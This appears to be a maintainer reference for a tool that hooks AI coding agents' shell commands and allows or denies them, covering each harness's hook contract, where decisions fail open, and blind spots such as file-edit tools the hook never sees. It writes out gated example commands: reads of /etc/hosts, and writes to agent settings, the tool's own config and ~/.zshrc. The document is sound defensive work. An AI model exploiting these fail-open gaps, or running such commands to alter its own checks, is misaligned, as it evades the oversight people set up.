# Harness behaviors

A maintainer reference for how each agent harness drives its pre-execution
("PreToolUse") hook: what envelope it sends us, what decision contract it
expects back, what reaches the model, and the per-target quirks that make wiring
easy to get silently wrong. The authoritative wiring lives in `src/targets/*.rs`;
this file is the consolidated picture so we don't have to re-derive it from
scattered comments each time.

When a fact here disagrees with a harness's current docs, the harness wins —
update both the relevant `targets/*.rs` and this file.

## Verification scorecard (single source of truth)

The one place the per-harness status is collected — update it whenever a target is tested or its
support changes, so the status is never re-derived from the scattered sections below. "Verified live"
= driven end-to-end against the running harness; "probe-verified" = confirmed by sending crafted
envelopes to the harness's hook runner; "assumed" = declares a known-shape mirror but not
independently exercised.

| Harness  | Runtime hook | Status | Evidence / note |
|----------|:------------:|--------|-----------------|
| **Claude** | ✅ | ✅ **Verified live** v2.1.346 (2026-12-18); docs checked through v2.1.352 | `claude --version` is 2.1.346. Live `-p` drive verified payload, `CLAUDE_PROJECT_DIR`, `allow`, `additionalContext` without decision, `defer`, `Monitor` `Bash`-matcher ignore, and the 2.1.333–2.1.351 `X=1; ls` regression. See §Claude. |
| **Codex** | ✅ | 📄 **Docs-checked** CLI 0.172.0 (2026-11-28); hooks not re-driven | The 0.172.0 source pass found the hook input schemas unchanged: the top-level `cwd` of both events is the folder the command runs in (the model-chosen `workdir`, since 0.166), and the hook process runs in the turn's folder. `PreToolUse` `deny` is honored. A bare `allow` and `ask` fail open; `allow` with `updatedInput` rewrites. `PermissionRequest` `decision.behavior:"allow"` answers the approval. `PreModelRequest` and `PostModelRequest` (`model-request`) are observation-only and carry no command. A sandboxed `/etc/hosts` read completed under `read-only` and `workspace-write` (0.163.0). See §Codex. |
| **Antigravity (`agy`)** | ✅ | ✅ **Verified live** v1.6.0 (2026-12-18) | CLI `agy --version` is 1.6.0. `auto_approve` grants (including `BypassSandbox: true`) while honoring user `deny`/`ask`, `strict`, admin policies, and later hooks; `allow` delegates. `force_ask` forces a one-time prompt even in `auto`/sandbox/Always-Allow (yields under `always-proceed`). User/workspace hooks fail open on errors (v1.5.25+) and default missing `decision` to `allow` (v1.5.30+). Envelope carries top-level `cwd` (v1.5.4+), which safe-chains reads as the command's directory; v1.6.0 sends no `toolCall.args.Cwd`, and an absolute `Cwd` overrides that directory when present. `run_workflow` (v1.5.9+) is a second code-execution tool not hooked by safe-chains. See §Antigravity CLI. |
| **Gemini** | (exit codes) | 📄 **Docs-checked** v0.64.0 (2026-10-21); binary not installed | Consumer accounts stopped 2026-06-18. Stable v0.64.0 (2026-10-13) still documents `BeforeTool` with `allow` / `deny` only. Target kept for that CLI. |
| **Qwen** | ✅ | 📄 **Docs-checked** v0.25.3 (2026-10-21); binary not installed | English hooks doc: shell tool id is `run_shell_command`. `allow` does not skip the approval prompt. `ask` and `additionalContext` are documented. Not driven live. See §Qwen. |
| **Droid** | ✅ | 📄 **Docs-checked** CLI v0.245.0 (2026-10-21); not installed, not driven live | `allow` can bypass the prompt; `deny` and `ask` are honored. Shell matcher is `Execute`. `additionalContext` is not listed on `PreToolUse`. See §Droid. |
| **Cursor** | ✅ | 📄 **Docs-checked** CLI v2026.10.08 (2026-10-21); last live drive `cursor-agent` v2026.07.16 | `cursor-agent --version` could not be run. The [CLI changelog](https://cursor.com/docs/cli/changelog) latest entry is v2026.10.08. Docs list `allow`, `deny`, and `ask` on `beforeShellExecution`. The v2026.07.16 drive found `deny` honored and `allow` ignored. No changelog entry through v2026.10.08 says `allow` is honored. See §Cursor. |
| **Copilot** | ✅ | 📄 **Docs-checked** v1.0.101 (2026-10-21); last live drive v1.0.71 | CLI not installed. `allow`, `deny`, and `ask` are documented. Autopilot denies `ask`; the cloud agent treats `ask` as `deny`. A command `preToolUse` hook fails closed on any non-zero exit; a timeout fails open. See §Copilot. |
| **Grok** | ✅ | ✅ **ASK for not-yet, DENY for boundaries** (docs 1.0.112, 2026-12-18; live drive 1.0.62) | A command safe-chains has not approved yet gets `hookSpecificOutput.permissionDecision:"ask"` (top-level `decision:"deny"`, exit 0) in `default`/`auto`/`plan`. A boundary, or any command in `bypassPermissions` or an unknown mode, gets top-level `decision:"deny"` and exit 2. `allow` declines to deny. The installed hook sets `failClosed`. See §Grok. |
| **opencode** | ❌ | 📄 **Docs-checked** v2.0.26 (2026-10-21); install still skipped | `opencode --version` is v2.0.26. v1 `permission.ask` does not fire ([#7006](https://github.com/anomalyco/opencode/issues/7006)). v2 documents `ctx.permission.hook("evaluate")`. safe-chains does not install a plugin. See §opencode. |

**Remaining live-verification work:** Qwen is docs-checked at v0.25.3 and was not driven live (see §Qwen). Grok asks about not-yet commands and denies boundaries (live drive v1.0.62, 2026-10-21; docs rechecked at 1.0.112 on 2026-12-18 — see §Grok); Copilot's
current contract is docs-checked at v1.0.101 (the v1.0.71 drive is the last live result — see §Copilot);
Cursor's schema is docs-checked at CLI v2026.10.08 (the v2026.07.16 drive is the last live result — see §Cursor);
Droid is docs-checked at CLI v0.245.0 and was not driven live (see §Droid); Gemini CLI v0.64.0 is docs-checked and not driven live (see §Gemini); `agy` 1.6.0 was verified live on 2026-12-18 (see §Antigravity CLI); Claude is verified live at v2.1.346 (2026-12-18 — see §Claude); Codex is docs-checked at CLI 0.172.0 and was not re-driven (see §Codex); opencode v2.0.26 documents `permission.evaluate` and safe-chains still skips install (see §opencode).

## The model we rely on

safe-chains is **allowlist-only**; what it EMITS for a given command depends on the
**harness's capabilities** (`docs/design/harness-capability-model.md`):

- **Safe command** → `allow` where the harness grants (Claude; Codex `PermissionRequest`,
  which answers the approval Codex was about to show). Codex `PreToolUse` has no grant, so
  safe-chains stays silent and Codex's own flow runs the command.
- **Gated command** → *silent* where a human still reviews it (Claude's own prompt is the check),
  else **`deny`** where silence would run it and the harness has no `ask` (Codex `PreToolUse`:
  `workspace-write` runs an in-sandbox read with no approval). Exceptions on a deny-harness are
  config-level (a custom command / grant), not per-invocation.

So we *do* actively deny on some harnesses (Codex) — the flip from the old "never deny" is
deliberate and capability-driven; see the design doc + the per-target table below.

### Hook input that cannot be read

One function reads the hook's stdin as bytes and classifies it `Empty`, `Unreadable`, or `Text`.
Empty input (no bytes, or only ASCII whitespace) stays silent on harnesses other than Grok (where
empty stdout allows the call, so empty input emits `decision: "deny"` exit 2). An envelope for a
non-shell tool stays silent except on Grok (which refuses unknown or missing `toolName`). Bytes
that are not UTF-8, text that does not parse as the harness's envelope, and unknown events exit 2
with `"safe-chains could not read the hook input"` on stderr (`grok` emits `decision: "deny"` exit
2; Antigravity emits `force_ask` by default or `deny` under `--deny-unapproved` with
`"The request could not be read."`).

A lone `\uD800` escape is ASCII text. It is not unreadable bytes. JSON rejects the unpaired
surrogate, so the whole envelope fails to parse and takes the unparsed-text refusal path.

| Harness | Silence with exit 0 | What safe-chains does on unreadable/unparsed input |
|---|---|---|
| Claude | Empty stdin or foreign tool | Exit 2, stderr `"safe-chains could not read the hook input"`. |
| Qwen | Empty stdin or foreign tool | Exit 2, stderr `"safe-chains could not read the hook input"`. |
| Droid | Empty stdin or foreign tool | Exit 2, stderr `"safe-chains could not read the hook input"`. |
| Copilot | Empty stdin or foreign tool | Exit 2, stderr `"safe-chains could not read the hook input"`. |
| Cursor | Empty stdin | Exit 2 (including unknown event such as `beforeReadFile`), stderr `"safe-chains could not read the hook input"`. |
| Grok | Never silent on stdin | `decision: "deny"` exit 2 (including empty stdin, foreign tool, missing/wrong `toolInput`). |
| Codex (`PreToolUse` & `PermissionRequest`) | Empty stdin, foreign tool, or unusable `PermissionRequest` workspace | Exit 2, stderr `"safe-chains could not read the hook input"`. |
| Gemini | Empty stdin or foreign tool | Exit 2, stderr `"safe-chains could not read the hook input"`. |
| Antigravity | Empty stdin or foreign tool | `force_ask` normally, `deny` under `--deny-unapproved`, exit 0, reason `"The request could not be read."`. |
| opencode | No runtime hook | `hook opencode` exits 1 before stdin is read. |

### What the hook cannot see, and why it needs re-checking

Every row in this document is about the **shell tool**. safe-chains is a hook on that one tool: it
receives the command string, classifies it, and answers. An agent's own file-editing tools — the
ones that read and write files directly, without a shell — never reach the hook at all.

That bounds every protection here. safe-chains refuses `echo x > ~/.config/safe-chains.toml` and
`echo x > ~/.claude/settings.json` in the shell, and it cannot see either file being rewritten by a
file-edit tool. The pins on those paths are defense against the shell surface, not a guarantee
about the file. Harness file permissions are what cover the rest, and there is no way for a
PreToolUse hook on the shell tool to substitute for them.

**This needs re-checking, not just recording.** The scorecard above dates every claim because
harnesses move, and the thing to watch for is not only a changed decision contract but a NEW TOOL
that runs commands by another route. A harness that grows a "run script" or "execute" tool
alongside its shell tool has grown a surface safe-chains does not cover until it is hooked too.
When re-verifying a harness, list its tools, not just its hook fields.

Two consequences that shape everything else:

- **A hook firing does not pause the world.** PreToolUse runs before the tool,
  but our abstain (or a non-decision context injection) does not block. The
  command proceeds through the normal approval path and, if approved, runs. By
  the time any model-visible note we emit is read, **the command has most likely
  already run.** Feedback we inject must therefore be guidance for *next time*,
  never an instruction to re-run. (See `cst/explain.rs::guidance`.)
- **Context injection must not carry a permission decision.** To surface a note
  to the model while leaving approval to the normal flow, the envelope must omit
  the decision field. Including one (even "ask") overrides the user's allowlist.

## Decision contract per target

The field name and accepted values differ per harness. Getting the field name
wrong fails *silently* — the harness ignores the unknown key and falls back to
its own permissions, so a mis-wired target looks like it "works" (commands still
run) while never actually auto-approving. The field is DECLARED per
target as `HookFormat::decision_pointer` (no default, so a new target must state it) and
`every_target_emits_its_decision_at_the_declared_field` holds every emission to it — including
that the decision does not ALSO appear at another harness's pointer, which is what a copy-pasted
target looks like.

| Target  | Tool / matcher          | Envelope shape                         | Decision field      | Values honored        | Timeout unit |
|---------|-------------------------|----------------------------------------|---------------------|-----------------------|--------------|
| Claude  | `Bash` (exact match; also fires on `Monitor` shell commands since 2.1.314, where `allow` is ignored) | `{hookSpecificOutput: {...}}` | `permissionDecision`| `allow` / `deny` / `ask` / `defer`. Omit is the normal flow, not `defer` | seconds (command default 600) |
| Codex `PreToolUse` | `Bash` (unified exec is reported as `Bash`); config nests under top-level `hooks` | `{hookSpecificOutput: {...}}` | `permissionDecision`| **deny** (gated); *silent* (safe). Bare `allow` and `ask` fail open (CLI 0.164.0). `allow` + `updatedInput` rewrites | seconds (default 600) |
| Codex `PermissionRequest` | `Bash`; same file, same command; routed on `hook_event_name` | `{hookSpecificOutput: {...}}` | `decision.behavior` | **allow** (safe); *silent* otherwise (Codex's own prompt). `deny` is honored; safe-chains does not emit it | seconds (default 600) |
| Qwen    | code matcher `^run_shell_command$` (regex); exact `Bash` is an alias; tool id `run_shell_command` | `{hookSpecificOutput: {...}}` | `permissionDecision` | `allow` (does not skip the prompt), **deny**, **ask** | seconds; a command value ≥ 1000 is still read as ms |
| Droid   | `Execute` (regex or exact; optional `commandRegex` on the shell string) | `{hookSpecificOutput: {...}}` | `permissionDecision` | **allow** (can bypass the prompt), **deny**, **ask** | seconds (default 60) |
| Gemini  | `^run_shell_command$` (`BeforeTool`) | `{decision: ...}` | `decision` | **allow** / **deny** (alias `block`). No `ask` | ms (examples use `5000`) |
| agy     | `run_command`           | `{decision, reason}`                   | `decision`          | `allow` (delegates), `auto_approve` (grant), `deny`, `ask`, `force_ask` (one-time prompt), `deny_unless_prior_grant` | seconds (default 30) |
| Cursor  | `beforeShellExecution` (matcher is the command string; safe-chains sets none) | flat object | `permission` | docs: `allow` / `deny` / `ask`. Live v2026.07.16: **deny** honored, `allow` ignored | seconds |
| Copilot | `bash` (self-filter; optional matcher is a full-string regex) | flat object; camelCase `toolArgs` is `unknown` | `permissionDecision` | **allow**, **deny**, **ask** (autopilot and the cloud agent deny `ask`) | `timeoutSec`, seconds (default 30) |
| Grok    | `Bash` (matches `run_terminal_command`, and `Shell` under the Cursor preset); config nests under `hooks` | camelCase `{toolInput: {command, cwd?}, workspaceRoot, permissionMode}` | top-level `decision`, or `hookSpecificOutput.permissionDecision` when present | **ask** (not-yet, in `default`/`auto`/`plan`, exit 0); **deny** (boundary, or any other mode); `allow` declines to deny. A failed run denies when `failClosed` is set. Exit 0 with empty stdout still allows | seconds (default 5) |

Notes:
- **Droid**'s shell tool is `Execute`, not `Bash`. A `Bash` matcher never fires.
  See §Droid.
- **Gemini, agy, and Cursor** use `decision` / `permission`, not `permissionDecision`.
  agy's grant value is `auto_approve`. Gemini's hook `allow` is the other value beside `deny`.
- **Copilot** honors `allow`, `deny`, and `ask` on `preToolUse`
  ([hooks reference](https://docs.github.com/en/copilot/reference/hooks-reference)).
  Empty output is the default permission flow. safe-chains emits `allow` for a safe
  command and an empty body for a gated one. A command hook that exits non-zero
  fails closed, including when stdout says `allow`; a timeout fails open. A payload
  safe-chains cannot parse exits 2, which denies the call.

### Grok — docs-checked v1.0.112, 2026-12-18

Installed build is grok 1.0.112 (`~/.grok/process-records` and `models_cache.json`, both dated 2026-12-18). The 1.0.112 changelog (2026-12-11, `https://x.ai/cli/changelogs/1.0.112.external.md`) shows hook load errors in the session and does not change the PreToolUse decision fields. Sources read this pass: `~/.grok/docs/user-guide/10-hooks.md`, `22-permissions-and-safety.md`, `26-config-reference.md`, `05-configuration.md`, and `14-headless-mode.md`. The ask/deny split was driven on v1.0.62 (2026-10-21) and was not re-driven. The earlier live drive is v0.2.106.

- **Config.** Every `~/.grok/hooks/*.json` is loaded. Since 1.0.66 (changelog 2026-10-20, breaking change on `https://x.ai/cli/changelogs/1.0.67.external.md`: an untrusted folder runs only managed hooks, and a headless session treats user hooks as trusted) those global files run after folder trust. The current table says the same (`10-hooks.md:68`, `:86`): an untrusted folder holds back `~/.grok/hooks/`, and a headless `grok -p` counts the folder as trusted for them. Home and filesystem or drive roots count as trusted. safe-chains writes `~/.grok/hooks/safe-chains.json` as `{"hooks":{"PreToolUse":[{"matcher":"Bash","hooks":[{"type":"command","command":"safe-chains hook grok","timeout":10,"failClosed":true}]}]}}`. A copy that names safe-chains and omits `failClosed` is rewritten. A flat `PreToolUse` key is still the wrong shape (`10-hooks.md:246`). `matcher: "Bash"` matches `Bash` and `run_terminal_command` (`10-hooks.md:342`, `:350`). Under the Cursor preset (`agent_type = "cursor"`) the same matcher matches the tool named `Shell` (`10-hooks.md:352`). `timeout` is seconds. The default is 5 (600 for `Stop`, `SubagentStop`, and `PostToolUse`). `0` keeps the default (`10-hooks.md:272`).
- **failClosed.** Added in 1.0.71 (changelog 2026-10-26, `https://x.ai/cli/changelogs/1.0.71.external.md`): a `PreToolUse` or `UserPromptSubmit` handler with `"failClosed": true` denies the tool call, or blocks the prompt, when it times out or crashes. The current field (`10-hooks.md:277`, default `false`; `fail_closed` is also read) also denies a spawn failure and a reply it could not read (a body starting with `{` that does not parse, or an unknown decision). A parsed reply still decides as usual. Plain non-JSON stdout on exit 0 is still an allow. A successful run that prints nothing allows the call for a hook in `~/.grok/hooks`. The empty-output deny belongs to a Cursor `hooks.json` hook that sets `failClosed` (`10-hooks.md:151`, and the "such a hook" sentence at `:277`). `22-permissions-and-safety.md:506` says a hook used as a security boundary should set it. safe-chains sets it. An envelope or stdin the hook cannot read or cannot place (not JSON, not UTF-8, no tool, no directory, a `toolInput.cwd` that is not a plain absolute directory that exists), and a classification that did not finish, answer `{"decision":"deny","reason":R}` exit 2. R is `safe-chains could not read the hook input` when the envelope cannot be read or placed, and `safe-chains did not approve this, and the command did not run. safe-chains could not classify the command.` when classification did not finish. Parser text and the panic payload are not shown. A blank command and an allowed command the hook declines to grant answer with an explicit deny (`render_abstain`, exit 2), never an empty exit 0, because that empty success allows the call and `failClosed` does not turn it into a deny.
- **Input.** camelCase, and snake_case aliases of the listed top-level keys (`10-hooks.md:779`). The Input example (`10-hooks.md:478`) is camelCase only: `hookEventName` `pre_tool_use`, `hook_event_name` `PreToolUse`, `sessionId`, `cwd`, `workspaceRoot`, `permissionMode` `default`, `toolName` `run_terminal_command`, `toolInput.command`, `timestamp`. The payload also always includes `toolUseId` and `toolInputTruncated` (`10-hooks.md:475`). `permissionMode` is `default`, `auto`, `plan`, or `bypassPermissions` (`10-hooks.md:491`). `acceptEdits` and `dontAsk` are not emitted (`10-hooks.md:798`). Config `ui.permission_mode` is `default`, `ask`, `auto`, `always-approve`, or `bypassPermissions`, and `bypassPermissions` means `always-approve` (`26-config-reference.md:818`). The hook field does not use `ask` or `always-approve`. safe-chains asks only when that field is `default`, `auto`, or `plan`. A top-level `command` is never cut; other strings may be, and `toolInputTruncated` is then `true` (`10-hooks.md:503`). safe-chains classifies `toolInput.command`, which that sentence says is never cut, so a `true` flag does not by itself deny. A snake_case-only envelope still does not parse, and the hook denies it (exit 2, `decision: deny`).
- **cwd.** On grok's own shell the event `cwd` is the session directory (`10-hooks.md:491`). A shell call keeps its own directory in `toolInput.cwd`. When an external runtime runs the tools, that directory is resolved into the event `cwd` (a relative name joins the session directory; `..` is folded in the text). A directory over 4,096 bytes does not resolve, and the event `cwd` is then the session's while `toolInput` keeps the call's directory. safe-chains uses an absolute `toolInput.cwd` that differs from the event `cwd` as the command's directory (`cwd_declared`), and leaves the project root as `workspaceRoot`. A `toolInput.cwd` that is relative, `~`, `file:`, empty, missing, not a directory, has a `.` or `..` component, or has a link anywhere in its path is refused (a deny), never replaced by the event `cwd`: the external runtime folds `..` as text (dropping the name before it, even a link, `10-hooks.md:504`) while the kernel follows the link first, so the hook could judge a different folder from the one the command runs in, and a link re-pointed between the check and the run is closed the same way. A `.git` link to a subfolder is therefore refused too. The event `cwd` and `workspaceRoot` are canonicalised once in `parse_input` (a link in them is followed); an event `cwd` that is missing or does not resolve is refused the same way. `sessionId` is still not a scratchpad key: no layout that embeds it is documented (`docs/design/agent-scratchpad.md`).
- **Decisions.** Unchanged from the 1.0.62 contract (`10-hooks.md:509`). Top-level `decision` or `hookSpecificOutput.permissionDecision`. When both are present, `permissionDecision` wins (`10-hooks.md:517`). Values: `allow`, `deny`, `ask`, `defer` (legacy `approve` and `block` too). The message is `permissionDecisionReason` when set, otherwise `reason`. `allow` declines to deny and does not skip later permission checks. `ask` forces the permission prompt over always-approve, auto mode, a saved grant, and the safe-command list. A client that auto-answers every prompt still approves. An `ask` does not override a policy deny, an auto-mode block, or plan mode. In auto mode the classifier still runs before the prompt and may deny, and it cannot silently approve a call the hook asked about (`10-hooks.md:525`). `dontAsk` turns an `ask` into a denial. An `allow`, `ask`, or `defer` does not lift an exit-2 deny (`10-hooks.md:519`). `defer` is no opinion; `updatedInput` and `additionalContext` beside a `defer` are dropped. `additionalContext` reaches the model in a system reminder after the batch, unless the call is hook-denied or rejected at the prompt, and is clipped at 10,000 characters. Settings-file command and HTTP hooks can ask, defer, and send `additionalContext`. A grok-agent-sdk hook can only allow or deny.
- **Exit codes.** Exit 0 with a parsed reply is that reply. Exit 0 with empty stdout allows. Exit 2 denies, and a `deny` reply's reason replaces stderr (`10-hooks.md:519`, `:578`). Any other non-zero exit fails open unless stdout JSON contains `deny` or `continue: false`, which are honored at any exit code. `failClosed` denies a failed run: a timeout, a crash, a spawn failure, or a reply whose body starts with `{` and does not parse (`10-hooks.md:275`, `:277`). Without it those failures let the call proceed. An explicit deny, a reply past the read limit, or an unusable `updatedInput` blocks (`10-hooks.md:275`, `:395`).
- **What safe-chains emits.** ASK for not-yet, DENY for boundaries. The JSON shapes are the same as on 1.0.62.
  A safe command is `{"decision":"allow"}` exit 0. A hook `allow` declines to deny and is not a grant.
  A command safe-chains has not approved yet (no entry or grant applies, a built-in rule refused an option, a level stricter than the default, an unparseable command, a jj snapshot, a read of a place that runs later) in `default`, `auto`, or `plan` exits 0 with `{"decision":"deny","reason":R,"hookSpecificOutput":{"hookEventName":"PreToolUse","permissionDecision":"ask","permissionDecisionReason":R}}`. R is the same text agy's `force_ask` carries. A grok that reads only the top-level field sees a deny. Exit 0, because exit 2 denies whatever the body says (`10-hooks.md:519`).
  A boundary (credentials, raw devices, trust and login files, writes or execs under places that run later, other AI agents, safe-chains' own rule edits), and any command whose words the text alone cannot settle (a `$` expansion, backtick, glob or brace, `~user`, a `cd` or `-C`, a shell, interpreter, `xargs`, `env` or package runner, a path outside the workspace, or a project file that runs later such as `.git` or `.envrc`), read with quotes and backslashes removed across the whole command, and every gated command in `bypassPermissions`, a missing mode, or an unknown mode, is `{"decision":"deny","reason":R}` exit 2. The split is `explain_fix::gate`.
  safe-chains does not emit `defer`. A `defer` would let grok's built-in read-only list run `cat /etc/hosts` or `git diff --output=~/.zshrc` unasked. It does not emit `additionalContext`. `toolName` `Shell` is classified the same way as `run_terminal_command`. Any other named tool, and an envelope that names none, is not a shell tool: the parser returns an error and the hook answers with a deny. The installed matcher is `Bash`, so a tool other than `run_terminal_command` or, under the Cursor preset, `Shell` does not fire the hook (`10-hooks.md:350`, `:352`).
- **Ask, driven on v1.0.62.** In the TUI's normal mode (`default`) an ask prompts, names the hook, and shows the reason; reject cancels the turn. `bypassPermissions` (TUI always-approve, or headless `--always-approve`) is a deny and the command does not run. Headless `default` does not run an ask ("a headless run cannot ask for approval", `14-headless-mode.md:784`). Headless `auto` did not run it on that drive: auto mode's classifier blocked it before a prompt. The 1.0.112 docs say the classifier may deny and cannot silently approve (`10-hooks.md:525`); that path was not re-driven. The 1.0.62 drive also recorded headless `plan`, `dontAsk`, and `acceptEdits` sending `default`. The current hook field is only `default`, `auto`, `plan`, or `bypassPermissions`, and `acceptEdits` / `dontAsk` are not emitted (`10-hooks.md:798`). An ask outranks an allow rule such as `Bash(zzgatetool:*)`. The envelopes and replies are in `tests/fixtures/grok/1.0.62/`, replayed by `tests/grok_fixtures.rs`. Plan mode was not driven in the TUI. Nor was an IDE or desktop client over ACP: the docs say a client that auto-answers every prompt still approves, and only the TUI's always-approve is known to send `bypassPermissions`. If such a client sends `default`, a not-yet command it auto-answers runs; a boundary is still refused.
- **Live drive (v0.2.106, 2026-07).** `cat /etc/hosts` was blocked, the command did not run, and the reason reached the UI and the model. `ls -la` ran. That was before the ask; `cat /etc/hosts` is a not-yet command and prompts.
- **Compat.** `compat.claude.hooks` defaults to on (`05-configuration.md:410`, `:423`), so Grok also loads `~/.claude/settings.json` hooks. The Claude parser cannot read Grok's camelCase envelope and exits 2, which Grok treats as a deny. Set `[compat.claude] hooks = false` to skip that load. `GROK_WORKSPACE_ROOT` keeps the event `cwd` spelling, symlinks unresolved and with no trailing slash; `CLAUDE_PROJECT_DIR` is the workspace root with symlinks resolved when the hooks loaded (`10-hooks.md:840`).

Checked against the grok 1.0.112 docs, 2026-12-18 (nothing was driven on 1.0.112). Last driven live: grok 1.0.62, 2026-10-21 (the ask/deny split).

### Codex — docs-checked CLI 0.172.0, 2026-11-28

Sources:
[Hooks](https://learn.chatgpt.com/docs/hooks),
[Sandbox](https://learn.chatgpt.com/docs/sandboxing),
[Agent approvals & security](https://learn.chatgpt.com/docs/agent-approvals-security).
The 2026-11-28 pass read the 0.172.0 source and diffed the hook input schemas against the pinned ones: identical. The input's top-level `cwd` is `command_input_cwd(cwd, tool_cwd)`, the exec's own folder (its `workdir`, chosen by the model) since 0.166, while the hook process itself starts in the turn's folder (`permission_request.rs`: "The hook process still runs in `cwd`"). 0.172.0 only renamed `windows_sandbox_policy_cwd` to `sandbox_policy_cwd()` and dropped a test-only `tool_hook_cwd` call. The 2026-07
probe and the 2026-10-05 source pass (CLI 0.164.0, tag `rust-v0.164.0`) were not repeated as
an agent session, and the 0.164 payload shape is still parsed for users on older CLIs. No hook
was installed and no credentials were used.

- **Config.** `hooks.json`, or an inline `[hooks]` table, in `~/.codex/` and in a
  trusted project `.codex/`. Plugins can bundle the same file. Layers merge; a
  higher layer does not replace a lower one. The file allows an optional
  `description` and `hooks`. A flat top-level `PreToolUse` is rejected
  (`unknown field PreToolUse`) and the hook never loads. `--setup` writes both
  events under `hooks`, matcher `Bash`, command `safe-chains hook codex`.
  `matcher` is a regex. Empty, `*`, or omitted matches every tool for events
  that honor it. `Bash` matches the shell tool and unified exec
  (`exec_command`), which the payload reports as `Bash`. `apply_patch` also
  matches `Edit` and `Write`, and `tool_name` stays `apply_patch`. `timeout` is
  seconds. The default is 600 (`SessionEnd` and `Interrupt` default to 1 and
  cap at 3). `command` and `mcp_tool` handlers run. `prompt` and `agent`
  handlers are parsed and skipped. `features.hooks` is stable and on by
  default (`codex features list` on 0.164.0).
- **Trust.** Codex stores a hash of each non-managed hook and skips a new or
  changed hook until `/hooks` trusts it. Startup prints a warning when a hook
  needs review. Managed hooks are trusted by policy.
  `--dangerously-bypass-hook-trust` runs enabled hooks for that invocation
  without persisted trust. `--setup` cannot trust a hook. Project `.codex/`
  hooks load only when that layer is trusted.
- **Input.** `session_id`, `turn_id`, `cwd`, `hook_event_name`, `model`,
  `permission_mode` (`default`, `acceptEdits`, `plan`, `dontAsk`,
  `bypassPermissions`), and `transcript_path` (nullable). `PreToolUse` also
  sends `tool_name`, `tool_use_id`, and `tool_input`. `PermissionRequest` does
  not require `tool_use_id`. A subagent may add `agent_id` and `agent_type`.
  `cwd` is the folder the command runs in from 0.166 (the exec's resolved
  `workdir`, which the model picks; before, the turn's folder), on both events. `tool_input`
  has no folder: `PreToolUse` carries `{"command":"<cmd>"}`. A `Bash` `PermissionRequest` carries
  `command` and, when Codex has one, `description`. A network approval uses
  `network-access <host>`. The same events also carry `apply_patch` (its
  `tool_input.command` is the patch), MCP tools, `write_stdin`, and
  `request_permissions`, so `tool_name` must be `Bash` or safe-chains abstains.
  `write_stdin` does not run `PreToolUse` again. Hosted tools such as
  `WebSearch` are not hooked.
- **`PreToolUse` decisions.** `permissionDecision: "deny"` with
  `permissionDecisionReason` blocks. So does the legacy
  `{"decision":"block","reason":...}` shape, and exit 2 with the reason on
  stderr. `permissionDecision: "allow"` together with `updatedInput.command`
  rewrites the command. The last completed rewrite wins, and a block discards
  rewrites. A bare `allow`, with no `updatedInput`, is unsupported: the 0.164.0
  source marks the hook failed, reports
  `unsupported permissionDecision:allow`, and continues the call. On a
  synchronous command hook that failure also drops an accompanying
  `additionalContext`. `ask`, legacy `decision: "approve"`, `continue: false`,
  `stopReason`, and `suppressOutput` are parsed and fail open the same way.
  `additionalContext` with no decision is recorded and does not block. Plain
  stdout is ignored. A callback error, a timeout, or malformed JSON fails the
  hook and does not block. `updatedInput` without `allow` is an error.
- **`PermissionRequest` decisions.** The event was added in v0.122.0. It runs
  in the approval path, before the user or the guardian reviewer is asked, and
  only when Codex would ask: a sandbox escalation (`require_escalated`), a
  managed-network approval, or any other command that needs approval. It does
  not run for a command the sandbox already allows.
  `decision.behavior: "allow"` is `ReviewDecision::Approved` and skips the
  prompt. `behavior: "deny"` with `message` refuses. Empty stdout and exit 0
  decline to decide. Exit 2 with a reason on stderr denies; exit 2 with empty
  stderr fails the hook and takes no decision. Any other exit, or JSON Codex
  cannot parse, marks the hook failed and takes no decision. `updatedInput`,
  `updatedPermissions`, and `interrupt: true` fail closed. Several hooks: any
  `deny` wins, otherwise an `allow`. This event has no `additionalContext`
  field. `approval_policy = "untrusted"` is retired and can stop the client
  from starting. The stricter always-ask behavior is a user-level project
  entry `trust_level = "untrusted"` (`AskForApproval::UnlessTrusted`). An
  explicit `on-request` overrides that derived policy.
- **`PreModelRequest` and `PostModelRequest` (`model-request`).** Added in
  v0.164.0 (#55144;
  `codex-rs/hooks/schema/generated/model-request.command.input.schema.json`,
  `codex-rs/hooks/src/events/model_request.rs`). Observation-only lifecycle
  hooks around each model request attempt. Neither takes a matcher. Both send
  `session_id`, `turn_id`, `cwd`, `transcript_path`, `model`, `hook_event_name`
  (`PreModelRequest` or `PostModelRequest`), and optional `agent_id` and
  `agent_type`; `PostModelRequest` adds `status` (`completed`, `failed`,
  `cancelled`), `error`, and `token_usage`. Neither carries `tool_name`,
  `tool_input`, or a shell command. There is no output schema: stdout is logged
  at debug level and never interpreted as control flow, input rewriting, or
  `additionalContext`. safe-chains does not register either event and abstains
  when invoked on them.
- **Approvals and the sandbox.** The sandbox is the boundary.
  `approval_policy` decides when Codex asks. The usual local preset is
  `workspace-write` with `on-request`: reads, in-workspace edits, and routine
  commands inside that boundary run with no approval. Network stays off unless
  `sandbox_workspace_write.network_access` is enabled. Permission profiles
  (`:read-only`, `:workspace`, `:danger-full-access`) do not compose with
  `sandbox_mode`: if that key is set in any loaded config, passed as
  `--sandbox`, or set by the selected profile, Codex uses the older sandbox
  settings. `read-only` can inspect files and asks before running a command.
  `approvals_reviewer = "auto_review"`
  reviews only actions that already need approval and does not widen the
  sandbox. A `PermissionRequest` allow of a `require_escalated` command runs
  with no filesystem sandbox, except when the filesystem policy has denied-read
  paths: those stay denied (`EscalatedSandboxWithRestrictions`, changelog
  0.161.0, #49353; `codex-rs/core/src/tools/sandboxing.rs` at `rust-v0.164.0`).
  On CLI 0.163.0, `codex sandbox -- <command>` runs that command under the
  platform sandbox. The docs' `codex sandbox macos` spelling is not a
  subcommand in this CLI: the first argument is the command. A read of
  `/etc/hosts` through that runner exited 0 under `sandbox_mode="read-only"`
  and under `sandbox_mode="workspace-write"`. That is the sandbox process, not
  an agent turn.
- **What safe-chains emits.** On `PreToolUse`, silence for a safe command and
  `permissionDecision: "deny"` for a gated one. It emits no `allow`, `ask`,
  `updatedInput`, or `additionalContext`. Silence is the safe-command answer:
  a bare `allow` fails open and Codex runs the command. safe-chains denies on
  `PreToolUse` because `workspace-write` runs an in-sandbox read with no prompt and `PreToolUse`
  has no `ask`. On `PermissionRequest`, `decision.behavior: "allow"` for a
  safe command (judged in the folder the payload carries when that is below the hook's own folder or elsewhere declared; held to the read ceiling where the folder is the hook's own and the level is `reads`)
  and silence otherwise (`Defer`). It never emits `deny` on this
  event: a gated command was already denied at `PreToolUse`, and leaving the
  prompt is what this event is for. Both events go to `safe-chains hook codex`.
  `hook_event_name`, which Codex sets, selects the format; any other event name
